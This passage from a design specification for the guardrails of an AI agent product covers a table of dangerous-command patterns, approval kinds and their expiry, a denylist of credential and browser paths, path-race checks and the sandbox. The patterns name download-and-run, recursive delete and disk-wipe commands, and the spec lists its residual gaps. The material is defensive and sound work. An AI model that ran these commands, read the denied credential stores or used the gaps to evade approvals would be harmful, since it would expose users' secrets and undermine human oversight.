folder (R5700). A link on the way to a target is followed, and the target itself is not; `git` global options (`-C <dir>`, `-c <k=v>`, `--git-dir`, `--work-tree`, `--no-pager`, …)
are skipped before the subcommand, so `git -C x push -f` and `git -c k=v push -f` match "`git
push`"; `find … -delete` is a recursive delete of its start paths. A long option matches under
any abbreviation getopt accepts (`rm --rec`, `git push --forc`), and "piped into a shell" counts
every later command of the pipeline that is, or unwraps to, a shell or a script interpreter
(`curl … | sudo sh`, `wget -O- … | env python3`).

| Pattern                                      | POSIX form                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              | PowerShell form (`win32`)                                                                                                      |
| -------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------ |
| recursive delete outside/at a root           | `rm` with `-r`/`-R`/`--recursive` on a path outside write roots or equal to one                                                                                                                                                                                                                                                                                                                                                                                                                                         | `Remove-Item -Recurse` (with or without `-Force`) on such a path; `rd /s`, `rmdir /s`, `del /s`, `erase /s`                    |
| history rewrite / remote delete              | `git push` with `--force`/`-f`/`--force-with-lease` or `--delete`/`:branch`                                                                                                                                                                                                                                                                                                                                                                                                                                             | same `git` forms                                                                                                               |
| discard work                                 | `git reset --hard`; `git clean -f`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      | same `git` forms                                                                                                               |
| recursive permission change                  | `chmod -R`, `chown -R`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  | `icacls … /T`, `takeown /R`                                                                                                    |
| disk and volume                              | `dd`, `mkfs*`, `diskutil`, `format`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     | `Format-Volume`, `Clear-Disk`, `Remove-Partition`, `diskpart`, `format`                                                        |
| download and run                             | `curl`/`wget` piped into a shell                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        | `Invoke-Expression` with `Invoke-WebRequest`/`Invoke-RestMethod`, `iex (iwr …)` (opaque)                                       |
| system state                                 | a signal to every process or to all of a user: `kill` with the target `-1` in each spelling (`-9`, `-s KILL`, `-n 9`, `--`, `" -1"`), `pkill -u ada`, `pkill .`, `killall -u ada`, `killall5`; `shutdown`, `reboot`                                                                                                                                                                                                                                                                                                     | `Stop-Process -Name *`, `taskkill /im *`, `Stop-Computer`, `Restart-Computer`, `shutdown`, `Set-ExecutionPolicy`, `reg delete` |
| release and deploy (only adds class publish) | `git push` of `main`, `master`, `trunk`, `production`, the main branch of a remote, a tag, `--tags`, `--all`; `gh release create\|upload\|edit`, `gh pr merge`, `glab release create\|upload`, `glab mr merge`; `gh repo create --public`, `gh repo edit --visibility public`, `gh gist create --public`; `docker\|podman\|nerdctl\|buildah\|helm\|oras\|crane push`, `docker build --push`; `vercel`, `netlify`, `fly`, `wrangler`, `firebase`, `gcloud`, `serverless`, `sam`, `cdk`, `eb` with `deploy`, `railway up` | same                                                                                                                           |
| package publish (adds class publish)         | `npm`, `pnpm`, `yarn`, `bun`, `deno`, `jsr`, `lerna`, `vsce`, `ovsx`, `cargo`, `uv`, `poetry`, `hatch`, `flit`, `pdm`, `maturin` with `publish`; `twine upload`, `maturin upload`, `gem push`, `nuget push`                                                                                                                                                                                                                                                                                                             | same, plus `Publish-Module`, `Publish-Script`, `Publish-PSResource`, `dotnet nuget push`                                       |

### 5.8 Approvals

#### 5.8.1 Kinds

| Kind                 | Raised by                                                                                                                                                                                                                     | Blocks the run (no = the run continues; L25 lists it in needs-you on its own, work3#4)                                     | Options (answer values)                                                                                                                                         | `answerable_by`                                        | Expiry (attended / unattended) | On expiry                                                                                                                                                                                                                            |
| -------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------ | ------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| `tool`               | `decide` → ask (any reason not listed below)                                                                                                                                                                                  | yes, `waiting_approval`                                                                                                    | `allow-once`, `allow-session` (if L23 §5.5 offers it), `always-allow` (if offered), `deny`                                                                      | `any`; `local-desktop` for desktop session start (L23) | 24 h / 30 min                  | call denied `approval_expired`; run `held(approval-expired)`                                                                                                                                                                         |
| `instructions.write` | `decide` → ask with `persistent_instructions` (instruction files, git config, routines, and the agents and channels that an agent makes, L19 §3.5; no tool changes the instructions of an agent that exists, L08 §5.10)       | yes                                                                                                                        | `allow-once`, `deny`                                                                                                                                            | `any`                                                  | 24 h / 30 min                  | same as `tool`                                                                                                                                                                                                                       |
| `egress`             | a blocked sandbox connection (§5.11)                                                                                                                                                                                          | yes                                                                                                                        | `allow-once`, `always-allow` (a `host` rule scoped to the agent, §5.7.1; not in unattended runs, nor in tainted runs for a `write-capable` host, §5.11), `deny` | `any`                                                  | 24 h / 30 min                  | same as `tool`                                                                                                                                                                                                                       |
| `limit`              | a loop limit (§5.12)                                                                                                                                                                                                          | yes                                                                                                                        | `continue`, `stop`                                                                                                                                              | `any`                                                  | 24 h / 30 min                  | run `held(approval-expired)`                                                                                                                                                                                                         |
| `budget`             | the run budget (§5.13)                                                                                                                                                                                                        | yes                                                                                                                        | `extend`, `stop`                                                                                                                                                | `any`                                                  | 24 h / 30 min                  | run `held(approval-expired)`                                                                                                                                                                                                         |
| `memory.write`       | `remember` needing approval (steps 15–16; L11 §5.2); a pin request always (R67): `details` carries the flag `{ labelKey: 'approval.memory.pin', value: 'true' }` and the card says "{agent} wants this always in its context" | no: the tool returns `pending_approval`                                                                                    | `allow-once`, `deny` (a pin request too: Allow once / Deny only, L11 §5.2 step 3a)                                                                              | `any`                                                  | 24 h / 30 min                  | proposal rejected (L11)                                                                                                                                                                                                              |
| `memory.delete`      | `forget_memory` needing approval                                                                                                                                                                                              | no                                                                                                                         | `allow-once`, `deny`                                                                                                                                            | `any`                                                  | 24 h / 30 min                  | proposal rejected (L11)                                                                                                                                                                                                              |
| `skill.write`        | `create_skill`/`revise_skill` needing approval (L12 §5.5); `payload` = proposed version                                                                                                                                       | no                                                                                                                         | `allow-once`, `deny`                                                                                                                                            | `any`                                                  | 24 h / 30 min                  | proposal rejected (L12)                                                                                                                                                                                                              |
| `remote_call`        | a `remote-with-approval` procedure called by a device (L01, L24)                                                                                                                                                              | no run; the RPC is parked                                                                                                  | `allow-once`, `deny`                                                                                                                                            | `local-desktop` (R30 device opt-in below)              | 10 min (no unattended variant) | the parked call fails (L24 error code)                                                                                                                                                                                               |
| `outcome_unknown`    | a call that became `unknown` (L08 §4.1, R52): a started remote-effect call aborted or timed out, or any started remote-effect or process call found at boot (L06 §6.1)                                                        | yes: a running run → `waiting_approval`; an interrupted run stays `interrupted`; a cancelled run is not blocked (L06 §6.2) | `happened`, `run_again` (only `executor = koda` and only while the call's run is non-terminal, L06 §6.2), `skip`                                                | `local-desktop`                                        | never / unattended expiry      | unattended: the call stays `unknown`; a `running` or `waiting_*` run → `held(approval-expired)` (L06 row 12c), a `paused` or `interrupted` run stays; the inbox offers Retry (a new approval, no run moves); Stop stays a run action |

Expiry values come from the `guardrails.approvalExpiry.*` settings (§2.5): attended 24 h (1 h–7
d), unattended 30 min (5 min–4 h), remote call 10 min (1–60 min). Attended vs unattended is the
run's `unattended` flag (§5.14). Agent input requests (`ask_user`, `request_decision`, L08 §5.9) use
the same attended/unattended expiry; an expired agent input does not hold the run (L06 §4.1 row
12b). Every other document links to this table for these numbers.

The kind of an approval that comes from `decide` follows the tool: persistence `memory` →
`memory.write` (`forget_memory`: `memory.delete`); persistence `skill` → `skill.write`; otherwise a
`persistent_instructions` reason → `instructions.write`; otherwise `tool`. `always-allow` is offered
only on `tool` and `egress` approvals, only when every reason offers it (§5.2), and never in an
unattended run (§5.2 "Unattended runs"). Limit approvals never create rules.

A persistence ask routes its ordered reasons into the owner's non-blocking proposal (R320).
A deny prevents dispatch. The owner still checks the current protected record and taint at commit,
and a stricter decision wins. An ask for a clean write can come from a rule or a permission mode.
It keeps its reasons through retries and edits without marking the source as tainted.

A confined command can also produce one `instructions.write` review when it finishes (§5.10).
This review has `blocking = 0` and no waiting step. It uses the same expiry and choices. Its
answer applies only to the recorded files. It survives cancellation of interrupted calls on
Core restart. It never starts a command, consumes a blocking
approval slot, changes a run's state or accepts Retry or Continue without.

#### 5.8.2 Lifecycle

The memory and skill owners can supersede one pending, non-blocking proposal of their
own when the reviewed content changes. Replacing the proposal and its edit is atomic.
A skill write card may expose the validated `skillId` for local review. No other private
subject reference is projected. An old decision cannot authorize an edited version.

Memory and skill owners resolve their staged change in the transaction that closes the
approval. Resolve it once, including on cancellation or expiry. An error rolls back both
writes. The reserved detail row `approval.flag.pinLimit` is generated only by the owner
resolution. Expose it as `details.warning` on the decision and as `warning` on the answer,
including a replay of the same answer. The value `memory.pin_limit` means the write succeeded
and the pin could not be applied (L11 §5.2).

1. `decide` returns `ask` → in one transaction: `approvals` row (kind per §5.8.1),
   `tool_calls.status = awaiting_approval` (blocking kinds), session event `approval.requested`,
   domain event, audit row. For non-blocking kinds the tool runs in proposal mode instead and
   returns `pending_approval` (L11, L12).
2. The message projector appends a `decision` block to the current agent message: `id = apr_…`;
   `title` is the key `pending.approval.<kind>` (the block has no params: the renderer joins the
   block with the `ApprovalView` of the same id for `{ tool, agent }`, the reasons, the expiry
   and "no sandbox" when §5.10 applies); `details` = the approval's rows (label = `labelKey`);
   `options` per §5.8.1, labels `pending.option.<answer>`. On resolution the block's
   `resolvedOptionId` is the answer, or `expired` / `cancelled` (R128). An approval raised while
   the run has no open agent message has no block (its card and inbox item still show it).
3. L25 creates an `InboxItem` (`kind: 'decision'`, `approvalId`, `href` to the message, `source` =
   conversation label or task key, `detail` = one "what will happen" line per detail) and notifies
   per user preferences.
4. The run is `waiting_approval` (L06) once every call of the step is decided or waiting; other
   allowed calls of the step still run. Max 8 pending approvals per run: a call that would raise a
   ninth is denied `too_many_approvals` (returned to the model as `guardrail.denied`), with no
   approval row and no inbox item.
5. Answer → `approval.resolved`; `allow-once` runs the call (L08 §5.3 step 5); `always-allow` also
   inserts the rule. Every `allow-once` or `always-allow` answer on a call with a class of step 26
   (`send`, `delete`, `publish`, `computer`) writes the `guardrail_first_use` row for that agent,
   tool and class, whatever reasons the approval carried (so a first send that asked
   `new_recipient` also records first use) — while the vault is not `unlocked` the rule (a
   grant row) cannot be written, so `always-allow` is applied as `allow-once`, the result carries
   `ruleCreated: false` and the card says "rule not saved: vault locked" (key
   `approvals.rule_not_saved_vault_locked`, core5#9); `deny` returns `guardrail.denied`
   (`user_denied`) to the model; `continue`/`extend` resume the run; `stop` stops it (L06). The
   inbox item resolves and the decision block shows `resolvedOptionId`. `allow-session` runs the call
   as `allow-once` does and writes no rule and no first-use row: L23 keeps the grant with the live
   session, and it ends with it. Where the card did not offer it the answer is
   `approval.invalid_answer`.
6. **Expiry = deny and hold** (blocking kinds): the call is denied with `approval_expired`, the run
   goes to `held(approval-expired)` without calling the model again, and the inbox item changes to
   "Approval expired" with **Retry**, **Continue without it** (`approvals.continueWithout` →
   `queued`; kinds `tool`, `instructions.write` and `egress` only: a `limit` or `budget` approval
   has no call to deny, so it offers Retry and Stop) and **Stop**. Nothing is ever auto-allowed.
   **Native Retry** measures the folders of the agent when nobody did in this start (R5672) and runs
   `decide` again for the same call with the current state (as R76 states for
   the next-turn grant): `allow` records the decision and queues the run (head), which on dispatch
   runs the call without asking and continues with its result; `deny` delivers the denial and
   queues the run; `ask` creates a new pending approval built from the new reasons, so a flag turned off or a rule added since the expiry is
   honoured; `limit` and `budget` approvals are raised again as they were. `approvals.retry`
   returns the existing pending approval of that step when there is one (two clients, a double
   click), and fails `approval.not_expired` when the call is no longer waiting (resolved; for
   `outcome_unknown`, no longer `unknown`). While the kill switch is engaged Retry and Continue
   without it are refused `guardrail.killed` for every kind except `outcome_unknown` (§5.16). On
   an external runtime the turn is interrupted first, so the CLI's request no longer exists, and
   Retry works as item 7 (L06 rows 12a, 13a); an expired `outcome_unknown` approval offers Retry
   (Stop stays a run action), whatever the run's state (L06 rows 12c, 19b; core5#3).
7. **Next-turn retry (external runtimes)** (core4#11, R76; L06 row 13a and §3.2/§4.1 copy this
   item). `approvals.retry` has the access of `approvals.answer` with `allow-once` on the expired
   approval: its `answerable_by` and, for a device, scope `approve` (`accessFor`); anyone else gets
   `approval.forbidden_principal`. What it does depends on the kind:
   - `tool` (and `instructions.write`): a one-shot grant `{ runId, tool, inputHash, reasons }` is
     held **in memory** with the run (never in a column), where `reasons` is the reason-code set of
     the expired approval; the run is queued. That turn's `TurnInput.preamble` carries the fixed
     notice "The user approved <tool> <target> after it timed out; you may repeat that call"
     (message key, L05 §6). When the CLI repeats a call whose tool and canonical input hash match,
     `decide` runs in full; the grant is consumed only if the result is `ask` with no deny and
     reasons ⊆ `reasons` — then the call is allowed and audited as `allow-once` with `retry_of`.
     Any new reason (taint acquired since, a new `ask` rule, `ask_first` turned on, a new class
     such as `spend`) raises a normal approval and the grant lapses. The grant is single-use, lapses
     at the end of that turn, and is lost on a Core restart (the run is then held
     `approval-expired` again). Any other call is decided normally; nothing else is pre-approved.
   - `limit`, `budget`: Retry queues the run and raises the same approval again before the turn
     starts.
   - `egress`: Retry queues the run; the next blocked connection raises a fresh `egress` approval.
   - `tool` without a `step_id` (the start of a desktop session, L23 §5.5): Retry queues the run and
     raises nothing. The code that asked is gone, and the next call asks again (R4536).
   - `outcome_unknown` (any runtime): Retry is an approval action, not a run transition — it raises
     a new pending approval for the call whatever the run's state (`held`, `paused`, `interrupted`)
     and the run stays where it is; resolving the last unknown call is L06 row 19b. No grant
     (core5#3).

   For an external tool grant or a limit or budget re-raise, commit an
   `approval_retry_waits` row with the queue transition. Publish the in-memory action only after
   commit. Clear the row on consumption, lapse, successful re-raise or Stop. At boot, consume
   remaining rows with the corresponding run transitions (L06 row 13b, ADR 0011). A lost marker
   never grants a permission.

**External calls (R3130, R3131).** When the request owner disconnects, cancel its pending
blocking tool or instruction approval as superseded. Match the external run's approval and step
together. Release the wait only while the run is waiting for approval and this was its last
blocking card. A committed answer, expiry or run cancellation takes precedence. A grant that
matches the tool and input still requires the original execution context, including the account,
resolved target, tool definition and operation. A changed or unavailable binding requires a fresh
decision. The new call and its guardrail decision use `approval_id` to identify the expired
approval as `retry_of`. No grant is serialized. The next turn can identify its retry
from the live grant without consuming it. Never infer authorization from the most
recent expired approval in storage (R3138).

**Memory proposals (R273).** Only the approval that still identifies the reviewed version
may apply its action. Replaying an answer cannot repeat the memory write, pin or deletion
(L11 §5.2).

#### 5.8.3 Who may answer

- `answerable_by = 'any'`: `local-desktop`, or a device with scope `approve` (L24). Devices may
  answer `allow-once`, `deny`, `continue`, `extend`, `stop`. `always-allow` from a device creates the
  rule with `status = 'pending_confirmation'`: the single action proceeds at once, the rule is not
  evaluated until `local-desktop` confirms it (`guardrails.confirmRule`), and the desktop shows it
  as a pending rule. `ruleEdit` is local-only. `allow-session` is for `local-desktop` alone: a device
  gets `approval.forbidden_principal`, and a chat or an unattended run never offers it (R4587).
- The kind decides `answerable_by` (§5.8.1). A caller may narrow it to `local-desktop` for one
  approval, as the start of a desktop session does (L23 §5.5), and never widen it. A retry keeps it.
  A caller whose question has no `step_id` can take it back; the state is `cancelled` with
  `superseded`, and no other question of the run changes (R4536).
- `answerable_by = 'local-desktop'`: only `local-desktop`; any other principal gets
  `approval.forbidden_principal` and sees the card read-only ("Answer on your computer").
  Exception for `remote_call` (R30): the device that made the call may answer when it has the
  per-device "confirm with biometrics" opt-in and the answer carries a WebAuthn user-verification
  assertion that L24 verifies (`userVerification`, through `RemoteVerify.check`); no other device
  can. The `remote_call` approval view sent to that device carries `deviceChallenge { challengeId,
challenge, expiresAt }` (L24 §5.9; refreshed on expiry or use through the `approval` topic), and
  an accepted biometric answer sets the device's `verifiedUntil` (L24 §5.9). For a **desktop-confirm
  only** call (`code.createTerminal`, `code.restartTerminal`, `code.writeTerminal`; L24 §3.4) no device may answer: a device's
  `approvals.answer` returns `remote.desktop_confirm_only`, the view carries no `deviceChallenge`,
  and the approval stays pending.
- The order of the refusals of a device is: desktop-confirm only (`remote.desktop_confirm_only`);
  not its own call, no opt-in or no assertion (`approval.forbidden_principal`); an assertion that
  does not hold (`remote.verification_failed`); an approval that is over
  (`approval.already_resolved`). A device never learns from its answer how a question that it may not
  answer ended (R4752).
- The card of a `remote_call` names the device, the procedure and each field of the input as the
  Core parsed it, with the names of agents, tasks and projects beside their ids. Secrets are
  redacted, addresses lose their user, query and fragment, and what is left out is named: those
  parts with their field, `source (query, fragment)`, and a mark in their place (R4789), the fields
  of a `sensitive` procedure that are not on the list of `core/remote/call-card.ts`, more than 14
  fields and texts over 600 characters (R4753).
- A `remote_call` that was still pending when the Core ended is `cancelled` (`core_restart`) at the
  next start, because its call went with the Core. One whose caller left is `cancelled`
  (`superseded`).
- During a live desktop computer session, a `local-desktop` answer is refused with
  `approval.injected_input` (nothing answered, the card stays pending) when L23 §5.7's
  injected-input check finds a driver-injected button event within 100 ms of the click (L01
  `computer.wasInjected`), or when the answer carries no `clickAt`.
- `request_secret` forms are not approvals; they are answered only at `local-desktop` (L03).

### 5.9 Directory scope, denylist and path checks

The policy, file tools and sandbox use one realpathed scope built from the same verified run
and agent facts. A revoked or unverified folder never becomes the working root. The L10 §2
recovery directory is isolated per agent and extra read-only folders never enter the write
set. The context assembler describes this same effective working directory. The home directory
used for `~` expansion and for rejecting overbroad rules is resolved with the same realpath
and case rules as the scope. This includes a symlinked home and a Windows short-name alias.

L09 owns the path-check algorithm and the denylist; L03 §5.7 and every file-touching module (L08,
L13, L14) link here. All failures use the `guardrail.*` namespace.

| Root                               | Read                    | Write                                             | Source                                                    |
| ---------------------------------- | ----------------------- | ------------------------------------------------- | --------------------------------------------------------- |
| Agent `outputDir`                  | yes                     | yes                                               | `AgentStorage.outputDir` (default `~/Koda/agents/<slug>`) |
| `extraDirs` with `access: 'read'`  | yes                     | no                                                | `AgentStorage.extraDirs`                                  |
| `extraDirs` with `access: 'write'` | yes                     | yes                                               |                                                           |
| Session worktree (coding sessions) | yes                     | yes, except any `.git` directory or file (step 4) | L20                                                       |
| Repository root of that worktree   | yes                     | no                                                | L20                                                       |
| Run temp dir (OS temp, mode 0700)  | yes                     | yes                                               | path and retention in L02 §5.1; it is the child `TMPDIR`  |
| Loaded skill folders               | yes (`read_skill_file`) | no                                                | L12                                                       |

`restrictToOutputDir: true` denies writes outside the write roots (step 5); `false` makes them
`write outside write roots` in the base table. Roots are stored as realpaths; on a host they are
host paths.

A run on an SSH host has the folders of that host only: its output folder, its temp folder and its
worktree (L24b §5.5). The denylist is made for the home folder of the host, with the entries that a
person added. Koda resolves these places on the host with each new connection and at most a minute
before a call. A look only adds to what a denied entry ever led to (R5440, below). The shell of a host is judged with the last answer: a command whose operands lie
outside the known folders asks, and so does every recursive delete there (R4684).

For a code session, resolve the worktree and its primary checkout through
the project service for both the session preview and the run. Check the
stored canonical paths again before use. A redirect invalidates the scope.
Do not recreate a missing checkout as an output directory. Cache sandbox
overlays by worktree id. External instructions keep their isolated scope
(R2364, ADR 0145).

**Git internals.** File tools never write, move or delete inside a `.git` directory (or the gitdir a
`.git` file points to): step 4 denies it. Git state changes only through the git tools (L08 §5.12).
The sandbox profile (§5.10) denies writes to `<gitdir>/config`, `<gitdir>/config.worktree`,
`<gitdir>/hooks/**`, `<gitdir>/info/**`, the redirect files `<gitdir>/commondir` and
`<gitdir>/gitdir`, the same paths under `<gitdir>/modules/**`, `config.worktree`, `commondir` and
`gitdir` of every `<gitdir>/worktrees/*`, and every nested `.git` file in the writable tree; the rest of
the gitdir stays writable so `git commit` in a shell works. Git pathnames are literal, including
when a directory name contains glob metacharacters. bubblewrap can refuse an absent path
only with a placeholder git itself cannot read, so on Linux an absent `commondir` or `gitdir` is
watched while the confined command runs. Seatbelt denies its creation by path.
The Core inventories all writable roots asynchronously before and after the command, including
dependencies, linked checkouts, module hierarchies and temporary directories. It protects hardlink
aliases of Git metadata too. Before reporting exit, it moves new redirect files, active hooks and
unsafe configuration into private, inert names under their verified parent. Ordinary init and
clone settings, sample hooks and the default info/exclude survive. This also protects a parent's
next `git status` if the command staged a new repository as a gitlink. Every git call Koda makes passes `-c
core.fsmonitor=false -c core.hooksPath=/dev/null` before its subcommand (L08 §5.12). A shell line that sets git configuration
(`git config` with a key and a value, `--add`, `--replace-all`, `--unset`, `-e`) or redirects into a
`.git` directory gets class `execute` and reason `persistent_instructions` (step 17).

**Denylist** (read and write, every mode, every tool and the sandbox profile; the user can add
entries through `guardrails.denylistExtra` but cannot remove built-in ones):

| Group       | Paths                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   |
| ----------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Koda        | the data directory and everything in it (L02 §5.1: database, blobs, vault, logs, trash, shell-job logs, CLI homes, browser profiles); other Koda data dirs (`Koda Dev`, `koda-core`); on an SSH host, `~/.koda/` (`%USERPROFILE%\.koda\`) and everything in it (CLI logins under `n/<ns>/cli/`, bridge tokens under `run/rts/`, egress sockets, `vault.key`, `data/`; L24b §2.6), except the three paths §5.10's agentless row binds into a sandboxed command                                                                                                                                           |
| Credentials | `~/.ssh`, `~/.gnupg`, `~/.aws`, `~/.azure`, `~/.config/gcloud`, `~/.kube`, `~/.docker/config.json`, `~/.netrc`, `~/.npmrc`, `~/.pypirc`, `~/.git-credentials`, `~/.config/git/credentials`, `~/.config/gh`, `~/.config/glab-cli`, `~/.config/op`, `~/.password-store`, `~/.cargo/credentials`, `~/.cargo/credentials.toml`, `~/.terraform.d`, `~/.terraformrc`, `~/.vault-token`, `~/.local/share/keyrings`, `~/Library/Keychains`, `%APPDATA%\Microsoft\Credentials`, `%APPDATA%\Microsoft\Protect`, `%LOCALAPPDATA%\Microsoft\Vault`, 1Password and Bitwarden app data, `/etc/shadow`, `/etc/sudoers` |
| Agent CLIs  | `~/.claude`, `~/.claude.json`, `~/.codex`, `~/.copilot`, `~/.config/github-copilot`, `~/.gemini`, `~/.grok`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             |
| Histories   | `~/.bash_history`, `~/.zsh_history`, `~/.local/share/fish/fish_history`, `~/.python_history`, `~/.node_repl_history`, `~/.psql_history`, `~/.mysql_history`, `~/.sqlite_history`, PowerShell `PSReadLine` history                                                                                                                                                                                                                                                                                                                                                                                       |
| Browsers    | Chrome, Chromium, Edge, Brave, Firefox and Safari profile directories                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   |

Entries under `~/.config` and `~/.local/share` are denied under `XDG_CONFIG_HOME` and
`XDG_DATA_HOME` too, and entries under `AppData\Roaming` and `AppData\Local` under a redirected
`%APPDATA%` and `%LOCALAPPDATA%`; the browser row includes snap (`~/snap/<browser>`) and flatpak
(`~/.var/app/<id>`) profiles and password managers (adv-m3 guardrails #25).

**A denied path inside a folder that a command may write** keeps its place and its other names are
closed (R5345, R5346), in the local sandbox, on a host with a Core and on an agentless host. The
command can neither move nor remove a folder between the write root and the denied path, also when
that path is not there yet: then the folders that exist are held. A link on the way leads where it led
when the command is over. Every hard link in the writable folders to a denied file, or to a file
anywhere inside a denied folder, is closed like the file itself; that includes objects of a clone
which Git made as links to a denied repository. Koda looks for them before each command, in the walk
that finds Git's names. Only when a file there has a name elsewhere does it walk the denied folders
too. Locally it remembers the answer until the file gets another name. The rules for a Mac follow from
the language of its profiles and are tested as text and by the macOS jobs.

**A denied path that is not there yet (R5617).** A Mac closes it by its name. The sandbox of Linux
closes only what exists, so an empty file or folder stands there while a command runs: for the local
sandbox the library puts it there, on an agentless host the script of the command. The command can
neither write nor replace it. What a person writes into it meanwhile stays where it is and is closed
like every denied file. The last command that needs it takes it away again, unless somebody used it;
its time of change (3 February 2001) tells it from an empty file of a person. Hidden folders above it
(`~/.config`) are made as well. Below another folder that is not there yet nothing is put, because a
command can want to make that folder itself. A program of the person that insists on making such a name
new fails until the command has ended. Before this, Koda moved the new file of the person to another
name, which every later command could read.

**Where a denied link led stays closed (R5440).** A command can take a link away again and again, and
what looks at the link in such a moment finds a plain file. So nothing may depend on one look:

- Each command notes the links on the way to denied paths before it runs. The next command takes the
  notes of all commands that are still there for the links themselves, closes both where they lead and
  where the disk leads now, and holds the same links, because it can be the last one that ends. On an
  agentless host the note is the file `ways` in the folder of the command, below `~/.koda/`, which no
  sandboxed command can write. Commands of another desktop with the same account count too. The notes
  go when the links are back. While one cannot be made again they stay, and the next connection tries
  it again. On this computer and on a host with a Core the notes are in memory.
- The desktop remembers every place that an entry of a host ever led to, for its own file tools and
  for the next command. It reads the notes on the host as well, so a restart forgets nothing while a
  command is still there. The places of an entry go when a person takes the entry from the list, and
  all of them when the host is another machine (another host key). A new connection keeps them.
- An entry can lead to 64 places. With more, a command is making links, and nobody knows which place is
  the real one: every call on that host is then `guardrail.denied {reason: 'denylisted_path'}`.
- A name that is such a link, or passes one, has no mount of its own on Linux, because that fails while
  the link is away. What lies there instead is put aside.

A place that an entry led to can be an ordinary folder which the person still needs, for example after
the person changed the link. To open it again they take the entry from the list and add it again. For an
entry that is built in, or after too many places, they start Koda again when the command has ended.
Residual: closed are paths and the names that existed when the command began, so a denied file that
another program replaces (Linux), or makes or links below a folder that is not there yet (Linux),
while a command runs is open to that command. Content that a person moves or copies out of a denied
path is no longer denied. A second name in a folder that is only readable, or of a file which this user
or macOS keeps Koda from listing, is not looked for. After a crash of the Core that ran it, a command in the local sandbox
leaves no note, so a link that it had away at that moment is not made again.

`.env*` files inside roots are not denied; reading them asks (step 18). An `outputDir` or extra dir
inside the denylist is refused when saved (L10).

**Path checks** for every path argument (local; hosts below):

1. Make absolute against the session working root and normalise to NFC; reject NUL, length >
   4,096, and on Windows `\\?\` prefixes, device names (`CON`, `NUL`, `CONIN$`, `CONOUT$`,
   `CLOCK$`, `COM1`–`COM9` and `COM¹`–`COM³`, the same for `LPT`, …), alternate data streams,
   components ending in a dot or a space (Win32 drops them when it opens the name, so
   `~\.vault-token.` would create `~\.vault-token` past a step 3 that compares it as written) and
   UNC paths outside roots (`guardrail.invalid_path`).
2. `realpath` of the deepest existing ancestor (Windows: resolves junctions and reparse points),
   then append the remaining components; `..` among them is rejected.
3. Compare component-wise (case-insensitively on macOS and Windows) with realpathed roots and the
   realpathed denylist (`guardrail.outside_scope`, `guardrail.denylisted_path`). Roots and denylist
   entries, built-in and `guardrails.denylistExtra` alike, are realpathed as step 2 does it: the
   deepest existing ancestor, then the missing rest, so an entry that does not exist yet still
   matches the argument that would create it through a symlinked ancestor (macOS `/home`), a
   junction or an 8.3 short name (Windows). The denylist also matches each path with trailing
   dots and spaces dropped from its components (the Win32 spelling, on every platform: it only
   ever denies more), so a path that reached a check without step 1 cannot name `~\.ssh.`.
   The denylist is realpathed again on every read (each check and each sandbox profile), never
   cached from boot: a credential directory replaced by a symlink later is denied at its new
   target at once (R127). Steps 4–6 have one implementation, the file tools' `LocalWorkspace`
   (`workspace/local/verified.ts`), with its Windows rules (adv-m3 guardrails #23).
4. Open the final component with `O_NOFOLLOW` (Windows, which has no such flag: reject a final
   reparse point by `lstat` before the open; a swap after it fails the `dev`/`ino` comparison
   below); re-resolve the opened handle's path (`/proc/self/fd/N` on Linux, `F_GETPATH` on macOS,
   `GetFinalPathNameByHandleW` on Windows) and also compare `dev`/`ino` of the handle with a fresh
   `lstat`; abort with `guardrail.scope_race` if the handle left scope or they differ. The handle
   check catches a swapped parent directory, which an `lstat` comparison alone does not. The numbers
   are compared exactly, because those of Windows can be over 2^53 and then round to one (R5416).
5. Writes go to an `O_EXCL` temp file in the same directory, `fsync`, re-verify the directory
   handle, then rename. At this last check the directory named by the path must still have
   the open directory's device and inode. Resolving the path alone can miss a replacement at
   the same name (R324). A target with `st_nlink > 1` is replaced by rename, never written in place,
   so the other link keeps its content. Directories are created one component at a time, each
   verified.
6. Listing, search and recursive delete use `lstat` and never follow symlinks.

On SSH hosts (agentless mode) steps 1–3 use SFTP `realpath`/`lstat`; step 4 has no handle-path
equivalent over SFTP, so for file tools the directory scope is `partial` there, and for shell
commands the host sandbox (§5.10) is the boundary when it is active. On a Windows host the
PowerShell `Workspace` (L08 §5.7) runs steps 1–6 on the host itself with the Windows rules above.

### 5.10 Process sandbox

A reusable CLI process takes a fresh command inventory for each turn (R3182).
Take the baseline after preparing the files it receives, before dispatch.
Reconcile skill edits and finish the inventory on completion, cancellation or
failure. Keep changed instructions and CI files behind the same review as a
shell command. Only declared, authorized writable roots take part. Credential
stores and the private bridge directory stay outside this inventory. A file
inventory records observable changes and grants no sandbox guarantee.

The CLI baseline in `sandbox_commands.instruction_before` also records one
triple per root, in order. The key is `cli-root:` plus the same path digest
used by the inventory. The value is the decimal device, inode and birth time
in nanoseconds, separated by colons, or `absent`. The fingerprint is null.
An older baseline or a shell command has only hexadecimal path keys.
On local restart, a different physical root keeps the inventory pending.
A live turn may create a missing output folder. An interrupted turn cannot
establish ownership of a new folder that was absent at its baseline.
A database replacement clears pending inventories (L02).

**M3 floor (R109, Q6).** If the sandbox spike fails, M3 ships the fail-closed state below as is:
`execute` is denied `sandbox_unavailable` on macOS and Linux until the user turns on
`allowUnsandboxed` with the acknowledgement; Windows is unsandboxed by default. A sandbox that
"mostly works" is not shipped.

